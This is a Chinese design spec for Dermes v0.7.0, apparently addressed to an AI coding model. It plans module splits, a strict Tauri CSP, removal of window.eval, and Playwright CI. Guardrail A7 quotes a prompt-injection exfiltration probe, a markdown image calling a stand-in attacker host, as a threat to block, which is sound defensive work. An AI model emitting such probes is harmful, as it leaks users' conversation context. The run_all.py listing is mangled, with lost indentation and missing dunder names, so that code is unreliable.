Dermes 19：v0.7.0 架构解耦瘦身、全量浏览器 CI 门禁与 CSP 纵深防御详细设计与实施文档（GPT-6.3 Astra 专版）

阶段定位与前置基线声明：

本文档（Doc 19）承接《Dermes 18：v0.6.2 全局偏好设置与多语言规范》（Milestone 13），定义 Dermes v0.7.0（Milestone 14 ～ Milestone 16） 的完整架构治理与工程加固方案。
前置门禁硬要求：执行模型（gpt-6.3-astra）必须先在 v0.6.1 基线上完整交付并通过 Doc 18（v0.6.2）的全部编译与浏览器验收测试后，方可启动本文档规划的 v0.7.0 施工。
阶段核心使命：用一次**"外部交互 100% 零行为变更"**的外科手术式解耦，彻底拆解早期遗留的三大巨石源码文件（hermes.rs 4,593 行、App.tsx 2,539+ 行、bots.rs 2,144 行），收紧 WebView CSP 纵深防御并消除 window.eval，同时把全套 11+ 套 Python 隔离测试与 Playwright 浏览器回归脚本正式接入 GitHub Actions CI。
0. v0.7.0 专属八条防越界铁律（Guardrails A1 ～ A8）

gpt-6.3-astra 在执行本阶段重构与加固时，必须无条件遵守以下 8 条铁律：

铁律 A1（外部行为与 IPC 契约 100% 冻结令）：
模块拆分里程碑（M14 & M15）属于纯结构重构。所有 Tauri Command 名称、参数与返回值 JSON 序列化结构、localStorage 存储键名、DOM role / aria-* / data-* / title 选择器、CSS 几何尺寸必须与 v0.6.2 保持字节级兼容，现有单测与浏览器回归脚本不得因重构而删减任何业务断言。
铁律 A2（单一 <Composer> 实例引用恒定令）：
抽离 App.tsx 内部 Hooks 时，<Composer> 必须继续在 App.tsx 主舞台同一 JSX 树位置保持唯一挂载，严禁因拆分容器组件导致切换会话、展开侧栏或窗口缩放（1200px ↔ 680px）时 <textarea> DOM 节点卸载重建（tests/workspace_browser.py 中 original === document.querySelector('main textarea') 必须 100% 恒成立）。
铁律 A3（单文件行数硬上限令）：
重构完成后，生产源码单文件（不含纯测试模块文件）行数必须满足：
src/App.tsx ≤ 750 行（仅负责顶层状态装配与浮层编排）；
src-tauri/src/hermes/ 下任一非测试 .rs 子文件 ≤ 700 行；
src-tauri/src/bots/ 下任一非测试 .rs 子文件 ≤ 650 行。
铁律 A4（pub 可见性最小化与导出兼容令）：
拆分 src-tauri/src/hermes.rs 为 src-tauri/src/hermes/mod.rs 目录模块时，hermes::* 对 lib.rs、transport.rs、management.rs、native_gateway/ 原有公开符号通过 pub use / pub(crate) use 原样重导出，子模块内部状态机（如 ResponseTracker、审批代次表）一律收敛为 pub(super)，杜绝跨模块野生访问。
铁律 A5（严格 CSP 零 unsafe-eval / 零内联脚本令）：
src-tauri/tauri.conf.json 的 "csp" 严禁再保持 null，也严禁在 script-src 中放行 'unsafe-inline' 或 'unsafe-eval'！
Doc 18 在 index.html 中引入的首帧零白闪初始化脚本必须迁入独立静态文件 public/theme-init.js 并通过 <script src="/theme-init.js"></script> 同步加载（命中 script-src 'self'，既零白闪又零内联脚本违规）。
铁律 A6（全面废除 WebviewWindow::eval 令）：
彻底删除 src-tauri/src/lib.rs 的 on_menu_event 中所有 window.eval(...) 字符串拼接调用！改用 Tauri 原生类型化事件 window.emit("dermes://menu-action", MenuActionPayload)，前端通过 @tauri-apps/api/event 的 listen 接收（在无 __TAURI_INTERNALS__ 或未注入 event mock 的测试环境下静默降级并保留 CustomEvent 监听兜底）。
铁律 A7（Markdown 外部远程图片防静默嗅探令）：
在严格 CSP（img-src 'self' asset: http://asset.localhost data: blob:）下，剪贴板/拖拽的本地 Base64 截图（data:image/...）100% 正常渲染；而模型回复或外部网页摘要中夹带的远程 http(s):// 图片标签（常见 Prompt Injection 数据外泄探针 ![](https://attacker.tld/leak?ctx=...)）严禁自动发起网络请求，必须在 MarkdownRenderer.tsx 的 img 组件中优雅降级渲染为可点击调用 open_external_url 的安全外链胶囊 [🖼 查看外部图片 · domain]。
铁律 A8（CI 浏览器回归确定性与零真实网络隔离令）：
接入 .github/workflows/ci.yml 的全套 tests/*_browser.py 与 tests/skills_ssh.py 必须在完全隔离的临时 HOME / HERMES_HOME / XDG_CONFIG_HOME / TMPDIR 下运行，使用 GitHub Actions macos-latest 预装浏览器（或 Playwright Chromium）与回环端口，单套脚本超时上限 90 秒，失败时自动上传截图与日志 Artifact 以便排障。
第一部分：三大巨石文件模块化拆解方案（M14 & M15）
1.1 Rust 后端 src-tauri/src/hermes.rs（4,593 行）七模块正交拆分（M14）

将原单文件 src-tauri/src/hermes.rs 拆解为 src-tauri/src/hermes/ 子模块树，按职责完全解耦"协议类型契约 · 节点探活 · SSE 帧状态机 · /v1/runs 传输 · /v1/responses 传输 · 运行中控制 · 集成测试"：

src-tauri/src/hermes/

├── mod.rs          (~160 行) 统一入口：重导出公开类型与 execute_agent_turn 路由分发

├── types.rs        (~250 行) NodeCapabilities, ConnectionStatus, SendMessagePayload, StreamEvent, ApiFailure

├── health.rs       (~220 行) check_node_health, probe_capabilities, parse_capabilities, 错误描述分类

├── sse.rs          (~560 行) consume_sse 与 ResponseTracker 增量帧解析状态机、早断流尾部核验辅助

├── runs.rs         (~310 行) stream_via_runs_api、fetch_run_status、早 EOF 终态对账与孤儿 run 回收

├── responses.rs    (~240 行) stream_via_responses_api、Responses 输入组装与多模态附件序列化

├── control.rs      (~230 行) stop_run, steer_run, respond_run_approval 及 approval_generations 代次缓存

└── tests/

    ├── mod.rs      (~320 行) Mock TCP/SSE Server 夹具 (spawn_mock, runs_node, RequestLog)

    ├── tracker.rs  (~850 行) ResponseTracker 帧投影、工具映射、审批去重与脱敏单测

    ├── streams.rs  (~920 行) Runs / Responses 全链路流式、早 EOF 对账、推理档位与分支上下文单测

    └── control.rs  (~540 行) Stop / Steer / Approval 代次保留与 `/p/<bot>/` 路由隔离单测



关键解耦边界准则：

sse.rs 中的 ResponseTracker 保持为纯同步无 I/O 状态机（输入 (event: &str, data: &str)，输出 Step），不持有 reqwest::Client，使得所有帧级边界测试毫秒级纯内存执行。
control.rs 中原本使用全局静态 OnceLock<StdMutex<HashMap<String, i64>>> 存储的 approval_generations，补充容量上限（最多保留最近 512 条 run_id::approval_id 记录，超出时 FIFO 淘汰最旧项），彻底消除长周期运行下的微小内存增长。
1.2 Rust 后端 src-tauri/src/bots.rs（2,144 行）五模块拆分（M14）

将原单文件 src-tauri/src/bots.rs 拆解为 src-tauri/src/bots/：t
src-tauri/src/bots/
├── mod.rs          (~190 行) BotSummary, CreateBotInput, UpdateBotInput, BotsWorkspaceState, ID 与路径校验
├── yaml_edit.rs    (~390 行) 行级非破坏 YAML 编辑器 (yaml_scalar, upsert_yaml_scalar, remove_yaml_leaf) 与原子落盘
├── workspace.rs    (~430 行) scan_local_bots_in, write_default_identity, fetch_gateway_bots, list_bots_workspace
├── cli.rs          (~290 行) resolve_hermes_cli, create_local_bot_in, delete_local_bot, write_bot_files_in
└── tests.rs        (~870 行) 原有全量 YAML 行级保留、可逆清空绑定、墓碑过滤与分身路由测试



### 1.3 前端 `src/App.tsx`（2,539+ 行）五大领域 Hook 抽离方案（M15）

在**严守铁律 A2（`<Composer>` 保持唯一挂载位置绝不重挂载）**的前提下，把塞在 `App.tsx` 内的 2,000 多行命令式业务逻辑抽离为 `src/hooks/` 下职责单一的 5 个自定义 Hook：

| 新建 Hook 文件 | 承接自原 `App.tsx` 的核心逻辑（基于 `v0.6.1` 行号） | 对外暴露的最小契约 |

| --- | --- | --- |

| **`src/hooks/useThreadStorage.ts`** | 原 L84-169 & L270-291 & L431-450：本地会话树加载/旧键迁移、`withoutImages` 防爆配额序列化、流式节流写盘、隐藏远端会话列表与回滚审计记录（`loadAudit`） | `{ threads, setThreads, threadsRef, draftsBySlot, setDraftsBySlot, hiddenRemoteIds, hideRemoteSession, rollbackNotes, appendRollbackNote }` |

| **`src/hooks/useSessionDirectories.ts`** | 原 L461-720：按 `(profileId, botId)` 分区的远端会话分页目录 `directories`、401/403 熔断登记 `recordDenial`、`loadPage`、`readThread`、`bindBotChat`、节点健康探针 `refreshHealth` 与 `botsWorkspace / catalog` 同步 | `{ connection, checkingHealth, botsWorkspace, catalog, models, skills, directories, reading, readError, loadPage, readThread, bindBotChat, refreshBots, refreshHealth, recordDenial }` |

| **`src/hooks/useStreamController.ts`** | 原 L360-414 & L810-947 & L1186-1556：单轮流式执行 `streamTurn`、`requestAnimationFrame` 文本/思考增量合并、`activeRequestId`、`handleCancelStream`、`handleSteer`（含锚点指纹与退稿恢复）、`handleDecideApproval` 与 `PausedUnknown` 解锁 | `{ activeRequestId, activeRequestIdRef, streamingBotId, streamingThreadIdRef, admitted, childScope, pendingApprovalRef, streamTurn, handleSteer, handleCancelStream, handleDecideApproval, handleResolveUnknown }` |

| **`src/hooks/useRoundtableRunner.ts`** | 原 L750-788 & L1557-1755：多专家圆桌创建、分身独立目录算力决议、2 轮 6 棒串行接力、`@bot` 点名队列、`[PASS]` 静默消隐与 `Esc` 全场中止 | `{ roundtableOpen, setRoundtableOpen, isRoundtableRunning, handleStartRoundtable, runRoundtableTurn }` |

| **`src/hooks/useGlobalShortcuts.ts`** | 原 L1065-1153：全局键盘快捷键分发（`⌘K`、`⌘M`、`⌘B`、`⌘I`、`⌘N`、`⌘⇧N`、`⌘⇧E`、`⌘,`、`⌘⇧,`、`⌘1..9`、分层 `Esc`、审批 `Y/S/N` 快捷键）以及 Tauri 原生菜单事件 `dermes://menu-action` 订阅 | `useGlobalShortcuts({ overlaysRef, keysRef, activeRequestIdRef, pendingApprovalRef })` |

重构后 `src/App.tsx` 瘦身至 **~620 行**，仅保留清晰的导航状态 `nav`、偏好 Context 注入、顶栏/侧栏/消息列表/`<Composer>` 主舞台渲染与模态框挂载。

## 第二部分：WebView `CSP` 纵深防御与消除 `window.eval` 详细实施代码（M16）

### 2.1 提取零白闪外置同步脚本：`public/theme-init.js` 与 `index.html`

1. **新建 `public/theme-init.js`**（Vite 构建时原样复制到 `dist/theme-init.js`，完全符合 `script-src 'self'`）：

```js

(function () {

  try {

    var raw = localStorage.getItem("dermes_ui_prefs_v1");

    var prefs = raw ? JSON.parse(raw) : {};

    var theme =

      prefs.theme === "light" || prefs.theme === "dark" ? prefs.theme : "system";

    var dark =

      theme === "dark" ||

      (theme === "system" &&

        window.matchMedia("(prefers-color-scheme: dark)").matches);

    var root = document.documentElement;

    root.classList.toggle("dark", dark);

    root.style.colorScheme = dark ? "dark" : "light";

    if (prefs.fontScale === "compact" || prefs.fontScale === "comfortable") {

      root.dataset.fontScale = prefs.fontScale;

    }

  } catch (_) {}

})();



更新 index.html（移除所有内联 <script> 代码块）：

<!doctype html>

<html lang="zh-CN">

  <head>

    <meta charset="UTF-8" />

    <meta name="viewport" content="width=device-width, initial-scale=1.0" />

    <title>Dermes</title>

    <script src="/theme-init.js"></script>

  </head>

  <body>

    <div id="root"></div>

    <script type="module" src="/src/main.tsx"></script>

  </body>

</html>

2.2 src-tauri/tauri.conf.json 严格 CSP 配置

将 "security": { "csp": null } 升级为以下最小权限白名单策略：

  "security": {

    "csp": "default-src 'none'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' asset: http://asset.localhost data: blob:; font-src 'self' data:; connect-src 'self' ipc: http://ipc.localhost; media-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'"

  }



逐项安全与兼容性核验说明：

script-src 'self'：彻底封死一切 XSS 内联脚本注入、javascript: URL 与 eval() / new Function() 执行；
style-src 'self' 'unsafe-inline'：保留 React 动态宽度 style={{ width }}、分身强调色圆点与 prism-react-renderer 代码高亮内联 token 样式正常工作；
img-src 'self' asset: http://asset.localhost data: blob:：允许应用打包图标与用户粘贴/拖拽的 data:image/... 多模态图片，物理级阻断对话 Markdown 中外部 https:// 追踪像素的自动请求（防 IP 与上下文侧信道外泄）；
connect-src 'self' ipc: http://ipc.localhost：前端 WebView 禁止直连任何公网服务器，100% 流量强制经由 Tauri Rust IPC 通道（开发态 tauri dev 下 Tauri v2 会自动向 connect-src / script-src 注入 Vite localhost:1420 HMR 地址，无需手工污染生产策略）。
2.3 MarkdownRenderer.tsx 外部远程图片安全胶囊降级（配合 img-src 策略）

在 src/components/MarkdownRenderer.tsx 的 ReactMarkdown components 映射中新增 img 处理器，避免外部 http(s):// 图片被 CSP 拦截后显示丑陋的裂开图标：

          img: ({ src, alt }) => {

            if (!src) return null;

            // 允许安全的内联 data:image / blob / 本地静态资源直接展示

            if (

              src.startsWith("data:image/") ||

              src.startsWith("blob:") ||

              src.startsWith("/")

            ) {

              return (

                <img

                  src={src}

                  alt={alt || "image"}

                  className="max-h-80 rounded-xl border border-black/[0.08] dark:border-white/[0.1] my-2 object-contain"

                />

              );

            }

            // 外部 http/https 图片不自动发起请求（防追踪像素泄露），渲染为显式可点外链胶囊

            if (src.startsWith("https://") || src.startsWith("http://")) {

              let host = "external";

              try {

                host = new URL(src).hostname;

              } catch {

                /* ignore */

              }

              return (

                <button

                  type="button"

                  onClick={() =>

                    void invoke("open_external_url", { url: src }).catch(() => {})

                  }

                  title={src}

                  className="inline-flex items-center gap-1.5 px-2.5 py-1 my-1 rounded-lg bg-black/[0.04] dark:bg-white/[0.07] hover:bg-black/[0.08] dark:hover:bg-white/[0.12] text-xs text-zinc-600 dark:text-zinc-300 transition-colors"

                >

                  <span>🖼</span>

                  <span className="truncate max-w-[18rem]">

                    {alt?.trim() || "在浏览器中查看外部图片"}

                  </span>

                  <span className="font-mono text-[10.5px] text-zinc-400">

                    ({host})

                  </span>

                </button>

              );

            }

            return null;

          },

2.4 废除 lib.rs 中的 window.eval，升级为类型化菜单事件（落实铁律 A6）
src-tauri/src/lib.rs（on_menu_event 改造）：

use tauri::Emitter;

#[derive(Clone, serde::Serialize)]

#[serde(rename_all = "camelCase")]

struct MenuActionEvent {

    kind: &'static str, // "shortcut" | "compute" | "settings"

    key: Option<String>,

    shift: bool,

}

// 在 on_menu_event(|app, event| { ... }) 中：

if let Some(window) = app.get_webview_window("main") {

    let id = event.id().as_ref();

    if id == "dermes-minimize" {

        let _ = window.minimize();

    } else if id == "dermes-compute" {

        let _ = window.emit("dermes://menu-action", MenuActionEvent {

            kind: "compute",

            key: None,

            shift: false,

        });

    } else if id == "dermes-settings" {

        let _ = window.emit("dermes://menu-action", MenuActionEvent {

            kind: "settings",

            key: None,

            shift: false,

        });

    } else if let Some(raw_key) = id.strip_prefix("dermes-key-") {

        let (key, shift) = match raw_key.strip_prefix("Shift+") {

            Some(rest) => (rest, true),

            None => (raw_key, false),

        };

        if matches!(

            key,

            "B" | "I" | "N" | "E" | "1" | "2" | "3" | "4" | "5" | "6" | "7" | "8" | "9"

        ) {

            let _ = window.emit("dermes://menu-action", MenuActionEvent {

                kind: "shortcut",

                key: Some(key.to_owned()),

                shift,

            });

        }

    }

}



前端 src/hooks/useGlobalShortcuts.ts 安全订阅：
仅当 typeof window !== "undefined" && "__TAURI_INTERNALS__" in window && typeof (window as any).__TAURI_INTERNALS__?.transformCallback === "function" 时动态调用 listen<MenuActionEvent>("dermes://menu-action", ...)（包裹 .catch(() => {}) 兼容 Playwright 合成 __TAURI_INTERNALS__ 仅实现 invoke 的轻量 Mock 环境！）。
第三部分：全量浏览器回归与 SSH 测试接入 GitHub Actions CI（M16）
3.1 新建统一隔离回归总控执行器：tests/run_all.py（完整源码）

新建 tests/run_all.py，支持本地与 GitHub Actions CI 一键串行/分组执行全部 Python 测试，并在无系统 Chrome 的 CI Runner 上自动回退使用 Playwright Chromium（channel="chrome" 不可用时无缝回退 pw.chromium.launch(headless=True)）：n
#!/usr/bin/env python3
"""Unified isolated runner for Dermes SSH helper and Playwright browser suites."""
from pathlib import Path
from tempfile import TemporaryDirectory
import os
import subprocess
import sys
import time

ROOT = Path(file).resolve().parents[1]
TESTS_DIR = ROOT / "tests"

SUITES = [
"skills_ssh.py",
"workspace_browser.py",
"session_browser.py",
"compute_browser.py",
"model_switch_browser.py",
"skills_browser.py",
"context_refs_browser.py",
"rollback_browser.py",
"subagents_browser.py",
"context_browser.py",
"settings_browser.py",  # v0.6.2 Doc 18 新增，若存在则自动纳入
]

def main() -> int:
dist_index = ROOT / "dist" / "index.html"
if not dist_index.is_file():
print("ERROR: dist/index.html missing. Run npm run build first.", file=sys.stderr)
return 1

screenshots_dir = os.environ.get("DERMES_SCREENSHOTS", "")

if screenshots_dir:

    Path(screenshots_dir).mkdir(parents=True, exist_ok=True)

failures: list[str] = []

for name in SUITES:

    script = TESTS_DIR / name

    if not script.is_file():

        continue

    with TemporaryDirectory(prefix="dermes-ci-") as sandbox:

        env = dict(os.environ)

        env["HOME"] = sandbox

        env["HERMES_HOME"] = str(Path(sandbox) / ".hermes")

        env["XDG_CONFIG_HOME"] = str(Path(sandbox) / ".config")

        env["PYTHONDONTWRITEBYTECODE"] = "1"

        start = time.monotonic()

        print(f"==> Running {name} ...", flush=True)

        proc = subprocess.run(

            [sys.executable, "-B", str(script)],

            cwd=str(ROOT),

            env=env,

            timeout=90,

        )

        elapsed = time.monotonic() - start

        if proc.returncode != 0:

            print(f"FAIL: {name} exited with {proc.returncode} ({elapsed:.1f}s)", file=sys.stderr)

            failures.append(name)

        else:

            print(f"PASS: {name} ({elapsed:.1f}s)", flush=True)

if failures:

    print(f"\nFailed suites ({len(failures)}): {', '.join(failures)}", file=sys.stderr)

    return 1

print("\nAll isolated Python & Playwright suites passed.")

return 0



if name == "main":
raise SystemExit(main())



> **浏览器启动兼容微调**：在 `tests/*_browser.py` 中将 `pw.chromium.launch(channel="chrome", headless=True)` 统一封装或支持环境变量 `DERMES_BROWSER_CHANNEL`（当环境未设或系统未装 Google Chrome App 时捕获异常自动回退 `pw.chromium.launch(headless=True)`），这样无论是本地装了 Chrome 的 Mac 还是纯净的 GitHub Actions Runner 都能 100% 稳定启动！

### 3.2 升级 `.github/workflows/ci.yml`（增加 Playwright 隔离浏览器回归与 CSP 门禁）

在现有 `.github/workflows/ci.yml` 的 `Run Rust tests` 步骤之后追加 Python & Playwright 浏览器回归步骤（使用虚拟环境缓存 Playwright 浏览器二进制，增量耗时仅 ~65 秒）：

```yaml

      - name: Set up Python for isolated browser & SSH suites

        uses: actions/setup-python@v5

        with:

          python-version: "3.12"

      - name: Cache Playwright Chromium

        id: pw-cache

        uses: actions/cache@v4

        with:

          path: ~/Library/Caches/ms-playwright

          key: playwright-macos-1.50

      - name: Install PyYAML & Playwright

        run: |

          python3 -m pip install --upgrade pip pyyaml playwright==1.50.0

          if [ "${{ steps.pw-cache.outputs.cache-hit }}" != "true" ]; then

            python3 -m playwright install chromium

          fi

      - name: Run isolated SSH & Playwright browser regression suites

        env:

          DERMES_SCREENSHOTS: ${{ runner.temp }}/dermes-ci-screenshots

        run: python3 tests/run_all.py

      - name: Upload screenshots on failure

        if: failure()

        uses: actions/upload-artifact@v4

        with:

          name: ci-browser-screenshots

          path: ${{ runner.temp }}/dermes-ci-screenshots

          if-no-files-found: ignore

第四部分：串行里程碑与 10 项验收标准（AC-V7-01 ～ AC-V7-10）
4.1 里程碑切分
Milestone 14（Rust 巨石模块拆解）：完成 src-tauri/src/hermes/（7 子模块 + 测试集）与 src-tauri/src/bots/（5 子模块）拆分，补充 approval_generations 512 条有界淘汰，cargo check --all-targets && cargo test 100% 零改动全绿。
Milestone 15（前端 App.tsx 五大 Hook 解耦）：抽离 src/hooks/{useThreadStorage,useSessionDirectories,useStreamController,useRoundtableRunner,useGlobalShortcuts}.ts，将 App.tsx 降至 ≤ 750 行，验证单一 <Composer> 实例恒定不重挂载。
Milestone 16（严格 CSP、消除 eval 与 GitHub Actions 全量浏览器 CI）：外置 public/theme-init.js、配置 tauri.conf.json 严格 CSP、改造 MarkdownRenderer 远程图片安全外链胶囊、替换 lib.rs window.eval 为 window.emit、落地 tests/run_all.py 并更新 .github/workflows/ci.yml，版本号推进至 0.7.0。
4.2 验收标准清单（AC-V7-01 ～ AC-V7-10）
AC-V7-01（源码体积达标）：wc -l 核验 src/App.tsx <= 750 行，src-tauri/src/hermes/ 与 src-tauri/src/bots/ 下所有非测试 .rs 文件均 <= 700 行。
AC-V7-02（单一输入框 DOM 引用恒定）：在 1200px ↔ 840px ↔ 680px 缩放、侧栏固定/浮动切换、跨空间与跨会话切换全过程中，document.querySelector('main textarea') 始终为同一 DOM 实例。
AC-V7-03（零内联脚本与严格 CSP 生效）：检查 dist/index.html 不含任何内联 <script>...</script> 正文，tauri.conf.json 的 security.csp 包含 script-src 'self' 且不含 'unsafe-inline' 或 'unsafe-eval'，冷启动深色模式依然零白闪。
AC-V7-04（零 window.eval 残留）：全局检索 src-tauri/src/ 确认 \.eval\( 出现次数为 0，macOS 原生菜单快捷键通过 window.emit("dermes://menu-action", ...) 正常触发算力透镜、设置、档案台、新建对话与 Markdown 导出。
AC-V7-05（多模态本地图渲染与外部追踪图阻断）：粘贴/拖拽的 data:image/png;base64,... 正常显示缩略图；回答 Markdown 中的 ![chart](https://example.com/a.png) 不发起任何图片 HTTP 请求，渲染为可点击外链胶囊并在点击时调用 open_external_url。
AC-V7-06（静态缓存有界性）：向 control.rs 的 remember_approval_generation 连续写入 600 条不同 key，断言表大小严格不超过 512 且最新条目命中。
AC-V7-07（无 Chrome 纯 Chromium 回退能力）：在未安装系统 Google Chrome App、仅装有 Playwright Chromium 的环境下，python3 tests/run_all.py 一次跑通全部 11+ 套测试脚本。
AC-V7-08（测试沙箱零宿主污染）：运行 python3 tests/run_all.py 前后，宿主机真实的 ~/.hermes 与 ~/.config/dermes 修改时间与内容 100% 不变。
AC-V7-09（CI 工作流语法与矩阵完整）：.github/workflows/ci.yml 包含前端类型检查、单测、构建、Rust 全目标检查、Rust 单测与 python3 tests/run_all.py 全链路步骤。
AC-V7-10（打包产物签名校验）：npm run tauri build 产出的 Dermes 0.7.0 .app 包在开启严格 CSP 后正常启动、毛玻璃渲染、流式问答与代码高亮无任何 Console CSP 报错。
第五部分：直接复制给 GPT-6.3 Astra 的启动提示词

将本文档导出保存为仓库内的 docs/19-V070-ARCHITECTURE-CI.md 后，在 v0.6.2 完成后直接复制以下指令发给 gpt-6.3-astra：v0.6.2 全局偏好设置已验收通过。现在请完整阅读 docs/19-V070-ARCHITECTURE-CI.md，无条件遵守第 0 节的 8 条防越界铁律（A1 ～ A8），串行执行 Milestone 14 → Milestone 15 → Milestone 16 交付 Dermes v0.7.0：

M14（Rust 模块解耦）：将 src-tauri/src/hermes.rs 拆分为 hermes/{mod,types,health,sse,runs,responses,control,tests}，将 src-tauri/src/bots.rs 拆分为 bots/{mod,yaml_edit,workspace,cli,tests}，为 approval_generations 增加 512 条 FIFO 上限，保持所有外部符号与 IPC JSON 100% 零回归，跑通 cargo check --all-targets && cargo test 后原子提交；
M15（前端 App.tsx 瘦身）：抽离 src/hooks/{useThreadStorage,useSessionDirectories,useStreamController,useRoundtableRunner,useGlobalShortcuts}.ts，将 src/App.tsx 压缩至 750 行以内，确保 <Composer> 单一挂载位置与 <textarea> DOM 引用恒定不变，跑通 npm test、npx tsc --noEmit && npm run build 与现有浏览器脚本后原子提交；
M16（严格 CSP + 废除 eval + 全量浏览器 CI）：将首帧主题初始化迁入 public/theme-init.js，在 src-tauri/tauri.conf.json 启用严格 CSP（script-src 'self'），在 MarkdownRenderer.tsx 将远程 http(s):// 图片安全降级为外链胶囊，将 lib.rs 中的 window.eval 全部替换为类型化 window.emit("dermes://menu-action", ...)，落地 tests/run_all.py（支持 Chrome / Playwright Chromium 自动回退）并接入 .github/workflows/ci.yml，更新版本号至 0.7.0 与 CHANGELOG.md。

最后完整执行 cargo check --all-targets、cargo test、npm test、npx tsc --noEmit && npm run build、python3 tests/run_all.py，逐项核验 AC-V7-01 ～ AC-V7-10 全部通过后提交汇报。